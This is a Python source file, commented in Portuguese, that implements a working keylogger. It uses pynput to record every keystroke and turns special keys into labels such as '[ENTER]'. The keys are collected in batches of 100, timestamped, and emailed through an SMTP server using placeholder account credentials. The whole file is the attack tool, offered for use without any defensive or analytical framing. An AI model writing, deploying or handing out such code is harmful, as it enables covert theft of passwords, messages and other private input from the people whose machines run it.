import datetime
import smtplib
from pynput import keyboard

MAX_BUFFER_SIZE = 100

# Dados do serviço de e-mail
server_url = "smtp.dominio.com"
port = 465
email = "seuemail@dominio.com"
password = "sua_senha_de_app"

full_log = ''
buffer_log = []
buffer_auto_send = False

# Efetua o envio do log gerado
def send_log():
    global server_url, port, email, password, full_log
    try:
        server = smtplib.SMTP_SSL(server_url, port)
        server.login(email, password)
        server.sendmail(email, email, full_log.encode('utf-8'))
        server.quit()
        print("E-mail com log enviado.")
    except Exception as e:
        print(f"Erro no envio SMTP: {e}")

# Formatação das teclas precionadas
# efetuando validação das teclas especiais
def format_key(key):
    try:
        return key.char
    except AttributeError:
        special_keys = {
            keyboard.Key.space: ' ',
            keyboard.Key.enter: '[ENTER]\n',
            keyboard.Key.tab: '[TAB]\t',
            keyboard.Key.backspace: '[BACKSPACE]',
            keyboard.Key.esc: '[ESC]',
            keyboard.Key.shift: '',
            keyboard.Key.ctrl: '',
            keyboard.Key.alt: ''
        }
        return special_keys.get(key, f'[{key.name.upper()}]')

# Captura as teclas precionas e insere no buffer
def on_press(key):
    global buffer_log, buffer_auto_send

    formatted = format_key(key)
    if formatted:
        buffer_log.append(formatted)
    if len(buffer_log) >= MAX_BUFFER_SIZE:
        buffer_auto_send = True
                 
# Recupera o log do buffer_log, e formata com timestamp para envio                 
def get_keylog_data():
    global buffer_log

    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log = f"Log at {timestamp}:\n{''.join(buffer_log)}"
    buffer_log = []
    return log

# Executa o ouvinte Listener capturando as teclas.
def main():
    global buffer_auto_send, full_log
    
    try:
        listener = keyboard.Listener(on_press=on_press)
        listener.start()
        print("Listener iniciado.")

        while True:
            if buffer_auto_send:
                full_log = get_keylog_data()
                send_log()
            buffer_auto_send = False
    except KeyboardInterrupt:
        listener.stop()
        listener.join()
    except Exception as e:
        print(f'Error: {e}')                

if __name__=="__main__":
    main()